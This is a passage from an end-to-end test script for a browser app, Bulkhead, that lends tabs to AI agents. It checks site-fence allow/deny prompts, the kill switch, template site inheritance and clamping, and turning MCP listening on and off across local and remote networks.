        await lend('app', P1, 'ag-atlas');
        await waitFor(async () => (await agents()).connected.includes('ag-atlas'), 9000, 'Atlas helper to reconnect for remembered app');
        const grant2 = (await lent()).find((g) => g.items.includes(P1));
        await rm.call('navigate', { tab: P1, url: mfeUrl });
        await waitFor(async () => (await app.page(P1, 'document.getElementById("pane")?.textContent')) === 'TRANSACTIONS_LOADED', 8000, 'rewarped app to render manifest without prompt');
        check(
          'future warp of the same promoted App inherits remembered cdn-a.app-assets.test automatically and renders with zero prompt',
          Array.isArray(grant2?.sites) && grant2.sites.includes(cdnA) && !grant2.sites.includes('app-assets.test') && (await state()).shell.sitePrompts.length === 0,
          { sites: grant2?.sites, prompts: (await state()).shell.sitePrompts },
        );
        await app.command({ type: 'return', id: P1 });
        await waitFor(async () => (await lent()).length === 0, 5000, 'app to return second time');

        // 3) Generic tab: trusted title (not page document.title), NO Remember button, hard backend refusal on remember: true, Allow (once) works without persisting, Deny suppresses repeats and notifies agent.
        await inSpace('sp-alpha');
        await app.page(work.id, `location.href = ${JSON.stringify(`${site.url}/work`)}`);
        await waitFor(async () => (await app.page(work.id, 'document.readyState + location.pathname')) === 'complete/work', 6000, 'work tab ready');
        await lend('tab', work.id, 'ag-atlas');
        await waitFor(async () => (await agents()).connected.includes('ag-atlas'), 9000, 'Atlas helper to connect for generic tab');
        const tabGrant = (await lent()).find((g) => g.items.includes(work.id));
        await rm.call('navigate', { tab: work.id, url: mfeUrl });
        await waitFor(async () => (await app.page(work.id, 'document.getElementById("pane")?.textContent')) === 'BLOCKED', 6000, 'generic tab manifest blocked');
        await app.seenOverlay(`Boolean(document.querySelector('[data-k="site-prompt"][data-site="cdn-a.app-assets.test"]'))`, 'generic tab prompt in overlay DOM');
        const tabPromptDom = await app.overlay(`(() => {
          const p = document.querySelector('[data-k="site-prompt"][data-site="cdn-a.app-assets.test"]');
          return p ? { allow: Boolean(p.querySelector('[data-k="sp-allow"]')), remember: Boolean(p.querySelector('[data-k="sp-remember"]')), deny: Boolean(p.querySelector('[data-k="sp-deny"]')), title: p.querySelector('[data-k="sp-title"]')?.textContent ?? '' } : null;
        })()`);
        const cfgBefore = fs.readFileSync(env.config, 'utf8');
        await app.command({ type: 'site-prompt', grant: tabGrant.id, site: cdnA, decision: 'allow', remember: true });
        const afterRefuse = await state();
        check(
          'generic tab allow prompt shows trusted title and NO Remember option, and backend strictly refuses remember: true without mutating grant or config',
          Boolean(tabPromptDom) && tabPromptDom.allow && !tabPromptDom.remember && tabPromptDom.deny && /^Alpha tab \(127\.0\.0\.1(:\d+)?\)$/.test(tabPromptDom.title) && !/Dashboard Subpage/.test(tabPromptDom.title) && /only available for promoted apps/i.test(afterRefuse.shell.notice ?? '') && afterRefuse.shell.sitePrompts.length === 1 && fs.readFileSync(env.config, 'utf8') === cfgBefore,
          { tabPromptDom, notice: afterRefuse.shell.notice, prompts: afterRefuse.shell.sitePrompts.length },
        );
        await app.command({ type: 'dismiss-notice' });

        // Click Allow (once) on generic tab: works for this grant only.
        await app.seenOverlay(`Boolean(document.querySelector('[data-k="site-prompt"][data-site="cdn-a.app-assets.test"] [data-k="sp-allow"]'))`, 'Allow button in overlay DOM');
        await app.overlay(`document.querySelector('[data-k="site-prompt"][data-site="cdn-a.app-assets.test"] [data-k="sp-allow"]').click()`);
        await waitFor(async () => (await app.page(work.id, 'document.getElementById("pane")?.textContent')) === 'TRANSACTIONS_LOADED', 8000, 'generic tab to render after Allow once');

        // Deny on sibling host cdn-b.app-assets.test: dismisses UI, suppresses repeat prompts, and reports denied by user to agent.
        await app.page(work.id, `window.__loadManifest(${JSON.stringify(siblingUrl)})`);
        await app.seenOverlay(`Boolean(document.querySelector('[data-k="site-prompt"][data-site="cdn-b.app-assets.test"] [data-k="sp-deny"]'))`, 'Deny button for cdn-b in overlay DOM');
        await app.overlay(`document.querySelector('[data-k="site-prompt"][data-site="cdn-b.app-assets.test"] [data-k="sp-deny"]').click()`);
        await waitFor(async () => (await state()).shell.sitePrompts.length === 0, 4000, 'denied prompt to dismiss');
        await app.page(work.id, `window.__loadManifest(${JSON.stringify(siblingUrl)})`);
        await nap(300);
        const snapDenied = (await rm.call('snapshot', { tab: work.id })).text;
        const listedDenied = JSON.parse((await rm.call('list_tabs')).text);
        check(
          'Deny on generic tab dismisses the prompt, suppresses repeat bursts, and reports denied by user in MCP',
          (await state()).shell.sitePrompts.length === 0 && cdnBHits === 0 && listedDenied.tabs[0]?.blocked?.some((b) => b.site === cdnB && b.status === 'denied') && /Blocked by site fence: cdn-b\.app-assets\.test \(xhr\) — denied by user/.test(snapDenied),
          { prompts: (await state()).shell.sitePrompts.length, blocked: listedDenied.tabs[0]?.blocked, snapHead: snapDenied.slice(0, 260) },
        );

        // 4) Re-warping the generic tab proves Allow (once) did NOT persist, and Kill Switch immediately clears open prompts.
        await app.command({ type: 'return', id: work.id });
        await waitFor(async () => (await lent()).length === 0, 5000, 'generic tab to return');
        await lend('tab', work.id, 'ag-atlas');
        await waitFor(async () => (await agents()).connected.includes('ag-atlas'), 9000, 'Atlas helper to reconnect');
        const tabGrant2 = (await lent()).find((g) => g.items.includes(work.id));
        await rm.call('navigate', { tab: work.id, url: mfeUrl });
        await waitFor(async () => (await state()).shell.sitePrompts.some((p) => p.site === cdnA), 5000, 'cdn-a prompt to reappear on fresh tab warp');
        await app.command({ type: 'kill-switch' });
        await waitFor(async () => (await lent()).length === 0 && (await state()).shell.sitePrompts.length === 0, 5000, 'kill switch to clear prompts');
        await app.seenOverlay(`document.querySelectorAll('[data-k="site-prompt"]').length === 0`, 'site-prompt overlay DOM cleared after kill switch');
        await app.choose('agents', null, 'MCP On');
        await waitFor(async () => (await agents()).mcp.on === true, 4000, 'MCP re-enabled before Onboard subtest');
        check(
          'generic tab Allow (once) does not persist across warps, and Kill Switch immediately clears open allow prompts',
          JSON.stringify(tabGrant2?.sites) === JSON.stringify(['127.0.0.1']) && (await state()).shell.sitePrompts.length === 0 && (await app.overlay(`document.querySelectorAll('[data-k="site-prompt"]').length`)) === 0,
          { sites: tabGrant2?.sites, prompts: (await state()).shell.sitePrompts.length },
        );
        await app.command({ type: 'dismiss-notice' });

        // 5) Pass 2 — Warp Sheet "Onboard" button (App-only, absent on generic tab) -> fills read-only prompt -> MCP list_tabs.asked.
        await inSpace('sp-alpha');
        await app.command({ type: 'warp-ask', what: 'tab', id: work.id, agent: 'ag-atlas' });
        await app.seen(`Boolean(document.querySelector('[data-k="warp-sheet"]'))`, 'warp sheet for generic tab');
        const tabHasOnboard = await dom(`Boolean(document.querySelector('[data-k="warp-onboard"]'))`);
        await app.command({ type: 'warp-cancel' });

        await app.command({ type: 'warp-ask', what: 'app', id: P1, agent: 'ag-atlas' });
        await app.seen(`Boolean(document.querySelector('[data-k="warp-onboard"]'))`, 'Onboard button on promoted App warp sheet');
        await dom(`document.querySelector('[data-k="warp-onboard"]').click()`);
        const onboardInput = await dom(`document.querySelector('[data-k="warp-note"]')?.value ?? ''`);
        await app.click('warp-go');
        await waitFor(async () => (await lent()).some((g) => g.items.includes(P1)), 5000, 'P1 lent via Onboard sheet');
        await waitFor(async () => (await agents()).connected.includes('ag-atlas'), 9000, 'Atlas connected for Onboard app');
        const onboardTabs = JSON.parse((await rm.call('list_tabs')).text).tabs;
        const onboardAsked = onboardTabs.find((t) => t.tab === P1)?.asked ?? '';
        check(
          'Warp sheet Onboard button is absent on generic tabs, present on promoted Apps, fills the read-only walkthrough prompt, and delivers it via MCP list_tabs.asked',
          tabHasOnboard === false && /read-only/i.test(onboardInput) && /do NOT submit forms/i.test(onboardInput) && /Allow & Remember/i.test(onboardAsked) && onboardAsked === onboardInput,
          { tabHasOnboard, onboardLen: onboardInput.length, askedMatch: onboardAsked === onboardInput },
        );

        // 6) Pass 2 — App Settings: inspect remembered site, remove while lent -> updates config, tightens live grant, next load blocks again.
        await app.command({ type: 'look', kind: 'app', id: P1 });
        await app.seen(`Boolean(document.querySelector('[data-k="app-site-remove"][data-site="cdn-a.app-assets.test"]'))`, 'remembered site Remove button in App settings');
        await dom(`document.querySelector('[data-k="app-site-remove"][data-site="cdn-a.app-assets.test"]').click()`);
        await app.seen(`Boolean(document.querySelector('[data-k="app-sites-empty"]'))`, 'empty remembered sites state');
        await app.command({ type: 'look-close' });
        await waitFor(() => !/cdn-a\.app-assets\.test/.test(fs.readFileSync(env.config, 'utf8')), 4000, 'config flush after removing remembered site');
        const tightenedGrant = (await lent()).find((g) => g.items.includes(P1));
        await rm.call('navigate', { tab: P1, url: mfeUrl });
        await waitFor(async () => (await app.page(P1, 'document.getElementById("pane")?.textContent')) === 'BLOCKED', 6000, 'removed site blocked again on live grant');
        await app.seenOverlay(`Boolean(document.querySelector('[data-k="site-prompt"][data-site="cdn-a.app-assets.test"] [data-k="sp-remember"]'))`, 'prompt reappeared after site removal');
        check(
          'App settings lists remembered sites with Remove; removing clears config, tightens active grant immediately, and blocks the host again',
          Array.isArray(tightenedGrant?.sites) && !tightenedGrant.sites.includes(cdnA) && !/cdn-a\.app-assets\.test/.test(fs.readFileSync(env.config, 'utf8')),
          { tightenedSites: tightenedGrant?.sites },
        );

        // 7) Pass 2 — Group Template carry-over: Allow & Remember on P1, promote grp-ops to template, place in sp-bravo (fenced) -> sp-alpha inherits, sp-bravo stays strictly clamped!
        await app.overlay(`document.querySelector('[data-k="site-prompt"][data-site="cdn-a.app-assets.test"] [data-k="sp-remember"]').click()`);
        await waitFor(async () => (await app.page(P1, 'document.getElementById("pane")?.textContent')) === 'TRANSACTIONS_LOADED', 8000, 'P1 re-remembered before template promotion');
        await app.command({ type: 'return', id: P1 });
        await waitFor(async () => (await lent()).length === 0, 5000, 'P1 returned before template-from-group');
        await app.command({ type: 'template-from-group', id: 'grp-ops' });
        const tplGroup = await waitFor(async () => (await state()).shell.groups.find((g) => g.kind === 'template' && g.name === 'Ops'), 5000, 'Ops group promoted to template');
        await app.command({ type: 'template-place', id: tplGroup.id, space: 'sp-bravo', on: true });

        // Warp template-backed P1 in sp-alpha -> inherits cdn-a.app-assets.test from template cleanly.
        await lend('app', P1, 'ag-atlas');
        await waitFor(async () => (await agents()).connected.includes('ag-atlas'), 9000, 'Atlas connected for template app in Alpha');
        const tplGrantAlpha = (await lent()).find((g) => g.items.includes(P1));
        await rm.call('navigate', { tab: P1, url: mfeUrl });
        await waitFor(async () => (await app.page(P1, 'document.getElementById("pane")?.textContent')) === 'TRANSACTIONS_LOADED', 8000, 'template app in Alpha renders manifest');
        await app.command({ type: 'return', id: P1 });
        await waitFor(async () => (await lent()).length === 0, 5000, 'Alpha template app returned');

        // Warp template-backed P1 in sp-bravo (agent.navigation: ["127.0.0.1"]) -> strictly clamped to 127.0.0.1!
        const P1_BRAVO = 'app:sp-bravo:app-p1';
        await inSpace('sp-bravo');
        await app.command({ type: 'open-app', id: P1_BRAVO });
        await waitFor(async () => (await state()).items.find((i) => i.id === P1_BRAVO)?.state === 'awake', 6000, 'Bravo template P1 awake');
        await lend('app', P1_BRAVO, 'ag-codex');
        const tplGrantBravo = (await lent()).find((g) => g.items.includes(P1_BRAVO));
        await app.page(P1_BRAVO, `location.href = ${JSON.stringify(mfeUrl)}`);
        await waitFor(async () => (await app.page(P1_BRAVO, 'document.getElementById("pane")?.textContent')) === 'BLOCKED', 6000, 'Bravo template app clamped by space policy');
        await app.seenOverlay(`Boolean(document.querySelector('[data-k="site-prompt"][data-site="cdn-a.app-assets.test"][data-status="policy_blocked"]'))`, 'Bravo policy_blocked prompt for template site');
        check(
          'Group Template carries AppDef.sites to unrestricted spaces while target Space agent.navigation strictly clamps it',
          Boolean(tplGrantAlpha?.sites?.includes(cdnA)) && JSON.stringify(tplGrantBravo?.sites) === JSON.stringify(['127.0.0.1']),
          { alphaSites: tplGrantAlpha?.sites, bravoSites: tplGrantBravo?.sites },
        );
        await app.command({ type: 'kill-switch' });
        await waitFor(async () => (await lent()).length === 0, 5000, 'template grants cleared');
        await app.choose('agents', null, 'MCP On');
        await waitFor(async () => Boolean((await agents()).local?.port), 5000, 'MCP re-enabled before MCP settings checks');
        localPort = (await agents()).local.port;
        await app.command({ type: 'template-place', id: tplGroup.id, space: 'sp-bravo', on: false });
        await inSpace('sp-alpha');
        await app.command({ type: 'dismiss-notice' });
        await app.page(work.id, `location.href = ${JSON.stringify(`${site.url}/work`)}`);
        await waitFor(async () => (await app.page(work.id, 'document.readyState + location.pathname')) === 'complete/work', 6000, 'work tab restored');
      } finally {
        cdnServer.close();
        unlistedServer.close();
      }
    });

    /* --- MCP: on or off, and the networks Bulkhead listens on --- */
    // This Mac's own loopback address stands for its address on a network here (the app is told
    // which with --test-networks, and by the `networks` control), so that nothing in a test
    // listens on a real network: macOS would ask whether to let connections in.
    await attempt('MCP on and off, and where it listens', async () => {
      const OFF = 'MCP is off (turn it on in the Agents menu)';
      const TAILSCALE = [{ network: 'tailscale', address: '127.0.0.1', name: 'utun9' }];
      const AS_IT_COMES = ['this_mac', 'zerotier', 'tailscale'];
      // The two choices as a menu shows them: MCP On, every network under MCP Listen On with
      // its tick, and the line under them that says what is listening.
      const choices = (items) => {
        const where = items.find((i) => i.label === 'MCP Listen On')?.submenu ?? [];
        return { on: items.find((i) => i.label === 'MCP On')?.checked ?? null, where: where.filter((i) => i.checked !== undefined).map((i) => `${i.checked ? '[x]' : '[ ]'} ${i.label}`), now: where.find((i) => i.checked === undefined)?.label ?? null };
      };
      // The agent area's own menu, and the Agents and Bulkhead menus of the menu bar as built.
      const everyMenu = async () => [choices(await app.menu('agents')), choices(await app.ctl('barMenu', { menu: 'Agents' })), choices(await app.ctl('barMenu', { menu: 'Bulkhead' }))];
      const alike = (list) => list.every((x) => JSON.stringify(x) === JSON.stringify(list[0]));
      const same = (a, b) => JSON.stringify(a) === JSON.stringify(b);
      const notice = async () => (await state()).shell.notice ?? '';
      const noticed = async (re, what) => {
        await waitFor(async () => re.test(await notice()), 4000, what).catch(() => {});
        return notice();
      };
      const tried = (p) => p.then((r) => `answered ${r.status}`, (e) => `failed: ${e.code ?? e.message}`);
      const diskMcp = () => JSON.parse(fs.readFileSync(paths.state, 'utf8')).mcp ?? null;
      const helperSince = (mark) => helperSays().slice(mark);

      await app.command({ type: 'dismiss-notice' });
      const first = await app.ctl('mcp');
      const atRest = await everyMenu();
      const WHERE = ['[x] This Mac (127.0.0.1)', '[x] ZeroTier (not on this Mac now)', '[x] Tailscale (127.0.0.1)', '[ ] Private LAN (not on this Mac now)'];
      check(
        "MCP's two choices are in the Bulkhead menu, the Agents menu and the agent area's own menu: MCP On, and MCP Listen On with every network and this Mac's address on it. As it comes it is on, and listens on this Mac and the overlay networks, not on a private LAN",
        alike(atRest) && atRest[0].on === true && same(atRest[0].where, WHERE) && atRest[0].now === `Listening now: 127.0.0.1:${localPort} (This Mac)` && (first.saved === null || first.saved?.on === true) && first.settings.on === true && same(first.settings.listenOn, AS_IT_COMES),
        { atRest, settings: first.settings, saved: first.saved },
      );

      // Two agents connected and at work: one on this Mac (CDP and MCP), one on another machine.
      await inSpace('sp-alpha');
      await lend('tab', spare.id, 'ag-claude', { mode: 'scripted' });
      const spareNow = await app.ctl('targetId', { id: spare.id });
      const c1 = await connect(localPort, claude.token);
      const s1 = (await c1.send('Target.attachToTarget', { targetId: spareNow, flatten: true })).result?.sessionId;
      const m1 = mcpClient(localPort, claude.token);
      await m1.init();
      const mine = JSON.parse((await m1.call('list_tabs')).text).tabs ?? [];
      await lend('tab', work.id, 'ag-atlas');
      await waitFor(async () => (await agents()).connected.includes('ag-atlas'), 9000, 'the helper to connect');
      const r1 = await cdpConnect(`ws://127.0.0.1:${helperPort}/agent/${atlas.token}/devtools/browser/bulkhead`);
      clients.push(r1);
      const rs1 = await attachTo(r1, '/work');
      const m2 = mcpClient(helperPort, atlas.token);
      await m2.init();
      const far = JSON.parse((await m2.call('list_tabs')).text).tabs ?? [];
      check('(two agents are connected and at work: one on this Mac by CDP and MCP, one on another machine through its helper)', Boolean(s1) && mine.some((t) => t.tab === spare.id) && Boolean(rs1.sessionId) && far.length === 1 && far[0].tab === work.id && (await listening(localPort)) && (await listening(remotePort)), { mine, far });

      // Off, from the agent area's menu, with something the agent asked for still under way.
      const slow = c1.send('Runtime.evaluate', { expression: 'new Promise((r) => setTimeout(() => r("late"), 1500))', awaitPromise: true, returnByValue: true }, s1);
      let mark = helperSays().length;
      const sent = Date.now();
      await app.choose('agents', null, 'MCP On');
      const off = await agents();
      const offPorts = [await listening(localPort), await listening(remotePort)];
      const [a, b] = await Promise.all([Promise.race([c1.closed, nap(4000).then(() => null)]), Promise.race([r1.closed, nap(4000).then(() => null)])]);
      const late = await Promise.race([slow, nap(2400).then(() => ({ nothing: true }))]);
      console.log(`      (MCP off: the connection on this Mac closed after ${a ? a.at - sent : '?'} ms (${a?.code} ${a?.reason}), the one through the helper after ${b ? b.at - sent : '?'} ms (${b?.code} ${b?.reason}))`);
      check(
        'MCP turned off in the menu: every agent is disconnected at once, on this Mac and on the other machine, and nothing is listening on either port',
        Boolean(a) && Boolean(b) && !late.result && off.mcp.on === false && off.local === null && off.remote === null && off.remoteOn.length === 0 && off.connected.length === 0 && off.list.every((x) => x.links === 0) && offPorts.every((x) => x === false),
        { closed: [a && a.at - sent, b && b.at - sent], late, off: { local: off.local, remote: off.remote, connected: off.connected, links: off.list.map((x) => x.links) }, offPorts },
      );
      const st = await state();
      const held = await lent();
      const covers = [await app.ctl('shieldOf', { id: spare.id }), await app.ctl('shieldOf', { id: work.id })];
      check(
        'what is lent stays lent: turning MCP off is about who can connect, not about what they hold. No page is still attached, and the window says what happened',
        held.length === 2 && covers.every((c) => c.channel === false) && st.shell.notice === 'MCP is off. Every agent is disconnected, and nothing listens until you turn it on again. What is lent stays lent (2 things). To take it back, return it or use the kill switch.' && st.shell.mcp.on === false,
        { held: held.map((g) => [g.agent, g.kind]), covers, notice: st.shell.notice },
      );
      await waitFor(() => /disconnected from Bulkhead/.test(helperSince(mark)), 4000, 'the helper to notice').catch(() => {});
      const direct = await tried(request(localPort, 'GET', `/agent/${claude.token}/json/version`));
      const oldMcp = await tried(m1.post({ jsonrpc: '2.0', id: 99, method: 'tools/list' }));
      const helperCdp = await request(helperPort, 'GET', `/agent/${atlas.token}/json/version`);
      const viaHelper = await m2.call('list_tabs');
      check(
        'the agents find nothing: the one on this Mac has no port to connect to, and the helper on the other machine, told that MCP is off, has nothing to offer its agent',
        direct.startsWith('failed') && oldMcp.startsWith('failed') && helperCdp.status === 503 && !/alice|\/work/.test(viaHelper.text) && /disconnected from Bulkhead: MCP is off/.test(helperSince(mark)),
        { direct, oldMcp, helperCdp: helperCdp.status, viaHelper: viaHelper.text || viaHelper.status, helper: helperSince(mark).slice(-200) },
      );

      const drawn = await app
        .seen(
          `(() => { const pill = document.querySelector('[data-k="mcp-off"]'); const sub = (id) => { const el = document.querySelector('[data-k="agent-sub-' + id + '"]'); return el ? el.textContent + (el.classList.contains('no') ? ' (marked)' : '') : null; }; return pill ? { pill: pill.textContent, subs: ['ag-claude', 'ag-codex', 'ag-atlas', 'ag-nightly'].map(sub) } : null; })()`,
          'the agent area to say MCP is off',
        )
        .catch(() => null);
      await dom(`document.querySelector('[data-k="agent-row-ag-codex"]').dispatchEvent(new MouseEvent('contextmenu', { bubbles: true, cancelable: true, clientX: 20, clientY: 20 }))`);
      await waitFor(async () => (await app.ctl('askedMenu'))?.kind === 'agent', 2000, "an agent's own menu to be asked for").catch(() => {});
      await app.click('mcp-off');
      const asked = await waitFor(async () => ((await app.ctl('askedMenu'))?.kind === 'agents' ? app.ctl('askedMenu') : null), 2000, 'the agents menu to be asked for').catch(() => app.ctl('askedMenu'));
      check('the agent area says so for as long as it is so: "MCP off" beside the kill switch, which opens the menu that turns it on, and under every agent', drawn?.pill === 'MCP off' && drawn.subs.every((x) => x === 'MCP off (marked)') && asked?.kind === 'agents', { drawn, asked });
      const offMenus = await everyMenu();
      const header = (await app.ctl('barMenu', { menu: 'Agents' })).find((i) => i.label === 'Claude')?.submenu?.[0]?.label ?? '';
      check(
        "every menu shows MCP unticked and says nothing is listening; the networks keep their ticks for when it is on again, and each agent's own menu says it can't connect",
        alike(offMenus) && offMenus[0].on === false && offMenus[0].now === 'MCP is off: nothing is listening' && same(offMenus[0].where, WHERE) && /^Claude · .+ · can't connect: MCP off$/.test(header),
        { menu: offMenus[0], alike: alike(offMenus), header },
      );
      check("the choice is on the disk as it is made, with this Mac's own state and not in the config", same(diskMcp(), { on: false, listenOn: AS_IT_COMES }) && !/^mcp\b/m.test(fs.readFileSync(env.config, 'utf8')), diskMcp());

      // An agent on another machine doesn't keep what it can't reach: its grant comes back by
      // itself, as it does when the agent never turns up. All the while its helper knocks.
      const cameBack = await waitFor(async () => (await lent()).every((g) => g.agent !== 'ag-atlas'), 12000, "Atlas's grant to come back").then(() => true, () => false);
      const backNote = await notice();
      await waitFor(() => /nothing is listening at/.test(helperSince(mark)), 6000, 'the helper to knock').catch(() => {});
      const stillOff = await agents();
      check(
        'what is lent to an agent on another machine comes back by itself while MCP keeps it out, with that as the reason; what is lent on this Mac waits. The helper knocks, and nothing opens',
        cameBack && /came back from Atlas: MCP is off \(turn it on in the Agents menu\)\.$/.test(backNote) && stillOff.grants.some((g) => g.agent === 'ag-claude' && g.kind !== 'own') && /nothing is listening at 127\.0\.0\.1:\d+/.test(helperSince(mark)) && stillOff.local === null && stillOff.remote === null && !(await listening(localPort)) && !(await listening(remotePort)),
        { cameBack, backNote, helper: helperSince(mark).slice(-200) },
      );

      // While it is off, nothing that would have Bulkhead listen can be started.
      const noToken = await app.ctl('agentToken', { agent: 'ag-codex' });
      await app.choose('agent', 'ag-codex', 'New Token…');
      const tokenNote = await noticed(/No token was made/, 'the token to be refused');
      const noCode = await app.ctl('pair', { agent: 'ag-nightly' });
      await app.choose('agents', null, 'Pair an Agent', 'Nightly');
      const codeNote = await noticed(/No pairing code was made/, 'the pairing code to be refused');
      const quiet = await agents();
      check(
        'while it is off no token is made and no pairing code: each is refused with the reason and what to do about it, in the menu too, and nothing opens',
        noToken.refused === `${OFF}, so an agent on this Mac couldn't connect with it` && tokenNote === `No token was made: ${OFF}, so an agent on this Mac couldn't connect with it.` && noCode.refused === `Bulkhead can't listen for it: ${OFF}` && codeNote === `No pairing code was made: Bulkhead can't listen for it: ${OFF}.` && same(quiet.tokens, ['ag-claude']) && quiet.waiting.length === 0 && quiet.local === null && quiet.remote === null,
        { noToken, tokenNote, noCode, codeNote, tokens: quiet.tokens },
      );
      await app.command({ type: 'warp-ask', what: 'app', id: 'app:sp-alpha:app-long', agent: 'ag-codex' });
      const sheetSays = await app.seen(`document.querySelector('[data-k="warp-barred"]')?.textContent ?? ''`, "the sheet to say the agent can't connect").catch(() => '');
      await app.click('warp-go');
      const lentOff = await waitFor(async () => (await lent()).find((g) => g.agent === 'ag-codex'), 5000, 'the app to be lent').catch(() => null);
      const lendNote = await notice();
      check(
        "lending is still yours to do while it is off: the sheet says first that the agent can't connect now, and the window says so again once it is lent",
        /^It can.t connect now: MCP is off \(turn it on in the Agents menu\)$/.test(sheetSays) && Boolean(lentOff) && /is lent to Codex, which can't connect: MCP is off \(turn it on in the Agents menu\)\.$/.test(lendNote),
        { sheetSays, lendNote },
      );
      await app.command({ type: 'return-all', agent: 'ag-codex' });
      await waitFor(async () => (await lent()).every((g) => g.agent !== 'ag-codex'), 4000, "Codex's app to come back");

      // On again, from the menu bar itself.
      await app.command({ type: 'dismiss-notice' });
      await app.ctl('barClick', { menu: 'Bulkhead', path: ['MCP On'] });
      await waitFor(() => listening(localPort), 4000, 'the listener on this Mac to come back');
      const onNote = await notice();
      const lentThen = await lent();
      const oldSession = await m1.call('list_tabs');
      const m3 = mcpClient(localPort, claude.token);
      await m3.init();
      const tabsAgain = JSON.parse((await m3.call('list_tabs')).text).tabs ?? [];
      const c2 = await connect(localPort, claude.token);
      const seenAgain = await targets(c2);
      const onMenus = await everyMenu();
      check(
        'turned on again from the Bulkhead menu, it is as it was: the same token works at the same port, the agent finds what it was lent (the window says that it can again), and a conversation that was ended stays ended',
        onNote === 'MCP is on. It listens on This Mac, ZeroTier and Tailscale, and only while there is an agent to listen for. 1 thing that is still lent can be reached by its agent again.' && lentThen.length === 1 && oldSession.status === 404 && tabsAgain.some((t) => t.tab === spare.id) && seenAgain.some((t) => t.targetId === spareNow) && (await agents()).local?.port === localPort && alike(onMenus) && onMenus[0].on === true && same(diskMcp(), { on: true, listenOn: AS_IT_COMES }),
        { onNote, lent: lentThen.map((g) => [g.agent, g.kind]), old: oldSession.status, tabsAgain, seen: seenAgain.map((t) => t.url), menu: onMenus[0] },
      );
      await lend('tab', work.id, 'ag-atlas');
      await waitFor(async () => (await agents()).connected.includes('ag-atlas'), 9000, 'the helper to connect again');
      const m4 = mcpClient(helperPort, atlas.token);
      await m4.init();
      const farAgain = JSON.parse((await m4.call('list_tabs')).text).tabs ?? [];
      check('and the helper on the other machine connects again by itself once something is lent to its agent', farAgain.length === 1 && farAgain[0].tab === work.id && (await listening(remotePort)), farAgain);

      // This Mac taken off the list: the agents here are cut off, the one elsewhere is not.
      await app.command({ type: 'dismiss-notice' });
      await app.ctl('barClick', { menu: 'Agents', path: ['MCP Listen On', 'This Mac'] });
      const half = await agents();
      const halfPorts = [await listening(localPort), await listening(remotePort)];
      const gone = await Promise.race([c2.closed, nap(4000).then(() => null)]);
      const halfDrawn = await app
        .seen(
          `(() => { const el = document.querySelector('[data-k="agent-sub-ag-claude"]'); return el && el.classList.contains('no') ? { claude: el.textContent, pill: Boolean(document.querySelector('[data-k="mcp-off"]')), atlas: document.querySelector('[data-k="agent-sub-ag-atlas"]')?.textContent ?? null } : null; })()`,
          "the agent area to say Claude can't connect",
        )
        .catch(() => null);
      const halfMenus = await everyMenu();
      check(
        "This Mac unticked under MCP Listen On: the agents on this Mac are cut off and their port is closed, and the agent on the other machine is untouched. The agent area says which agents can't connect",
        Boolean(gone) && half.local === null && same(halfPorts, [false, true]) && half.connected.includes('ag-atlas') && halfDrawn?.claude === 'MCP not on This Mac' && halfDrawn.pill === false && /^(Connected|Working)$/.test(halfDrawn.atlas ?? '') && alike(halfMenus) && halfMenus[0].where[0] === '[ ] This Mac (127.0.0.1)' && halfMenus[0].now === `Listening now: 127.0.0.1:${remotePort} (Tailscale)` && (await notice()) === 'MCP listens on ZeroTier and Tailscale.',
        { gone: Boolean(gone), half: { local: half.local, connected: half.connected }, halfPorts, halfDrawn, menu: halfMenus[0], notice: await notice() },
      );
      await app.choose('agents', null, 'MCP Listen On', 'This Mac');
      await waitFor(() => listening(localPort), 4000, 'the listener on this Mac to come back');
      check('ticked again, the agents on this Mac can connect as before', (await request(localPort, 'GET', `/agent/${claude.token}/json/version`)).status === 200 && same((await agents()).mcp.listenOn, AS_IT_COMES));

      // A private LAN is listened on only when it is chosen. Here this Mac is on a LAN and on
      // no overlay network, with something lent to an agent on another machine.
      await app.command({ type: 'dismiss-notice' });
      const LAN = "this Mac isn't on ZeroTier or Tailscale right now; it is on Private LAN (127.0.0.1), which MCP isn't set to listen on";
      mark = helperSays().length;
      await app.ctl('networks', { list: [{ network: 'private_lan', address: '127.0.0.1', name: 'en0' }] });
      const onLan = await agents();
      const lanPort = await listening(remotePort);
      const lanNote = await noticed(/Nothing is listening for/, 'the window to say why nothing listens');
      const lanCode = await app.ctl('pair', { agent: 'ag-nightly' });
      const lanMenus = await everyMenu();
      check(
        "on a private LAN and no overlay network, with MCP as it comes: nothing listens for other machines, the helper is cut off, and no pairing code is made. The window says why and what would have to be chosen; Bulkhead doesn't choose it, and doesn't listen on this Mac's own address in its place",
        onLan.remote === null && onLan.remoteOn.length === 0 && onLan.connected.length === 0 && lanPort === false && onLan.grants.some((g) => g.agent === 'ag-atlas') && lanNote === `Nothing is listening for Atlas: ${LAN}.` && lanCode.refused === `Bulkhead can't listen for it: ${LAN}` && onLan.waiting.length === 0 && alike(lanMenus) && same(lanMenus[0].where.slice(1), ['[x] ZeroTier (not on this Mac now)', '[x] Tailscale (not on this Mac now)', '[ ] Private LAN (127.0.0.1)']),
        { onLan: { remote: onLan.remote, connected: onLan.connected }, lanPort, lanNote, lanCode, menu: lanMenus[0] },
      );
      await waitFor(() => /disconnected from Bulkhead/.test(helperSince(mark)), 4000, 'the helper to be told').catch(() => {});
      check('the helper is told only that the address it came in by is closed, and nothing of which networks this Mac is on', /disconnected from Bulkhead: Bulkhead no longer listens on 127\.0\.0\.1/.test(helperSince(mark)) && !/Private LAN|ZeroTier|Tailscale/.test(helperSince(mark)), helperSince(mark).slice(-300));

      // Chosen, it is listened on; taken off again, it closes at once.
      await app.choose('agents', null, 'MCP Listen On', 'Private LAN');
      const chosenNote = await notice();
      const offer = await app.ctl('pair', { agent: 'ag-nightly' });
      const lanOn = await agents();
      check(
        'chosen under MCP Listen On, with a warning of what a LAN is, Bulkhead listens there, and a pairing code names that address',
        chosenNote === 'MCP listens on This Mac, ZeroTier, Tailscale and Private LAN. On a private LAN, anything on that network can reach the port; only an agent you have paired gets past it.' && /^bhk1_/.test(offer.code ?? '') && offer.host === '127.0.0.1' && offer.port === remotePort && offer.network === 'Private LAN' && same(lanOn.remoteOn, [{ host: '127.0.0.1', port: remotePort, network: 'private_lan' }]) && (await listening(remotePort)) && same(diskMcp(), { on: true, listenOn: [...AS_IT_COMES, 'private_lan'] }),
        { chosenNote, offer: { ...offer, code: 'x' }, remoteOn: lanOn.remoteOn },
      );
      await app.choose('agents', null, 'MCP Listen On', 'Private LAN');
      const lanOff = await agents();
